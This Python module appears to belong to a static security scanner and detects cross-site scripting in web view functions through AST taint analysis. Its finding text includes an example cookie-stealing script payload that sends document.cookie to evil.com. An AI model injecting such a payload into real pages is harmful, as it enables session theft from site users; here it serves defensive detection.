"""XSS detection via AST analysis."""
import ast
import re
from typing import Dict, List, Optional, Set
from .base import (
    BaseAnalyzer,
    _ParsedSource,
    _SINK_XSS,
    _TAG_ASSIGN,
    _TAG_BINOP,
    _TAG_CALL,
    _TAG_JOINEDSTR,
    extract_var_name,
    find_tainted_binop_child,
    is_node_tainted,
    is_user_input_name,
    reconstruct_binop_string,
    track_tainted_assign,
)
from ..models.finding import Finding, Severity, VulnerabilityType

HTML_TAG_PATTERN = re.compile(r"<[a-zA-Z][^>]*>")


def _make_finding(endpoint: str, file_path: str, line: int, code: str, variable: str, context: str) -> Finding:
    return Finding(
        vuln_type=VulnerabilityType.XSS,
        severity=Severity.CRITICAL,
        endpoint=endpoint,
        file=file_path,
        line=line,
        code_snippet=code,
        explanation=(
            f"Variable '{variable}' appears to contain user input that is "
            f"included in HTML output without escaping ({context}). "
            f"An attacker can inject '<script>document.location="
            f"\"http://evil.com/?c=\"+document.cookie</script>' to steal cookies."
        ),
        fix_recommendation="Escape all user input before including in HTML.",
        fix_before=f'return f"<h1>{{{variable}}}</h1>"',
        fix_after=f'from markupsafe import escape\nreturn f"<h1>{{escape({variable})}}</h1>"',
        reference="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html",
        source="SAST",
    )


def _is_render_template_string(node: ast.Call) -> bool:
    fn = node.func
    ft = type(fn)
    if ft is ast.Name:
        return fn.id == "render_template_string"
    if ft is ast.Attribute:
        return fn.attr == "render_template_string"
    return False


def analyze_parsed(
    parsed: _ParsedSource,
    endpoint: str,
    file_path: str,
    findings: List[Finding],
    assign_taint: Optional[Dict[int, bool]] = None,
) -> None:
    """Run XSS detection against pre-extracted AST events."""
    if not (parsed.sink_mask & _SINK_XSS):
        return

    tainted_vars: Set[str] = set()
    events = parsed.events
    n = len(events)
    i = 0
    while i < n:
        tag, node, end_idx = events[i]
        if tag == _TAG_ASSIGN:
            track_tainted_assign(parsed, i, node, tainted_vars, assign_taint)
        elif tag == _TAG_JOINEDSTR:
            const_parts: List[str] = []
            for value in node.values:
                if type(value) is ast.Constant and isinstance(value.value, str):
                    const_parts.append(value.value)
            if const_parts and HTML_TAG_PATTERN.search(
                const_parts[0] if len(const_parts) == 1 else "".join(const_parts)
            ):
                has_taint = False
                culprit_var = ""
                for value in node.values:
                    if type(value) is ast.FormattedValue:
                        var_name = extract_var_name(value.value)
                        if is_node_tainted(parsed, value.value, tainted_vars) or (
                            var_name and is_user_input_name(parsed, var_name)
                        ):
                            has_taint = True
                            culprit_var = var_name or culprit_var
                if has_taint:
                    findings.append(_make_finding(
                        endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                        culprit_var or "input", "f-string with HTML tags"
                    ))
        elif tag == _TAG_BINOP:
            op_t = type(node.op)
            if op_t is ast.Add:
                full_string = reconstruct_binop_string(node, "")
                if HTML_TAG_PATTERN.search(full_string):
                    tainted_node = find_tainted_binop_child(parsed, node, tainted_vars)
                    if tainted_node is not None:
                        var_name = extract_var_name(tainted_node) or "input"
                        findings.append(_make_finding(
                            endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                            var_name, "concatenation with HTML tags"
                        ))
                        i = end_idx
                        continue
            elif op_t is ast.Mod:
                if type(node.left) is ast.Constant and isinstance(node.left.value, str):
                    if HTML_TAG_PATTERN.search(node.left.value) and is_node_tainted(
                        parsed, node.right, tainted_vars
                    ):
                        var_name = extract_var_name(node.right) or "input"
                        findings.append(_make_finding(
                            endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                            var_name, "% formatting with HTML tags"
                        ))
                        i = end_idx
                        continue
        elif tag == _TAG_CALL:
            fn = node.func
            if type(fn) is ast.Attribute and fn.attr == "format":
                if type(fn.value) is ast.Constant and isinstance(fn.value.value, str):
                    if HTML_TAG_PATTERN.search(fn.value.value):
                        flagged = False
                        for arg in node.args:
                            if is_node_tainted(parsed, arg, tainted_vars):
                                var_name = extract_var_name(arg) or "input"
                                findings.append(_make_finding(
                                    endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                                    var_name, "str.format() with HTML tags"
                                ))
                                flagged = True
                                break
                        if flagged:
                            i = end_idx
                            continue
                        for kw in node.keywords:
                            if is_node_tainted(parsed, kw.value, tainted_vars):
                                var_name = kw.arg or "input"
                                findings.append(_make_finding(
                                    endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                                    var_name, "str.format() with HTML tags"
                                ))
                                flagged = True
                                break
                        if flagged:
                            i = end_idx
                            continue
            if _is_render_template_string(node) and node.args:
                arg = node.args[0]
                if is_node_tainted(parsed, arg, tainted_vars):
                    var_name = extract_var_name(arg) or "input"
                    findings.append(_make_finding(
                        endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                        var_name, "render_template_string with user input"
                    ))
                elif type(arg) is ast.Name:
                    if is_user_input_name(parsed, arg.id):
                        findings.append(_make_finding(
                            endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                            arg.id, "render_template_string with user input variable"
                        ))
                elif type(arg) is ast.JoinedStr:
                    for value in arg.values:
                        if type(value) is ast.FormattedValue:
                            var_name = extract_var_name(value.value)
                            if var_name and is_user_input_name(parsed, var_name):
                                findings.append(_make_finding(
                                    endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                                    var_name, "render_template_string with user input in f-string"
                                ))
        i += 1


class XSSAnalyzer(BaseAnalyzer):
    """Detects Cross-Site Scripting risks in view function source code.

    Looks for:
    - f-strings containing HTML tags with user-input variables
    - render_template_string() calls with user-controlled input
    """

    def analyze(self) -> List[Finding]:
        analyze_parsed(self._parsed, self.endpoint, self.file_path, self.findings)
        return self.findings

    def _flag(self, line: int, code: str, variable: str, context: str) -> None:
        self.findings.append(_make_finding(self.endpoint, self.file_path, line, code, variable, context))
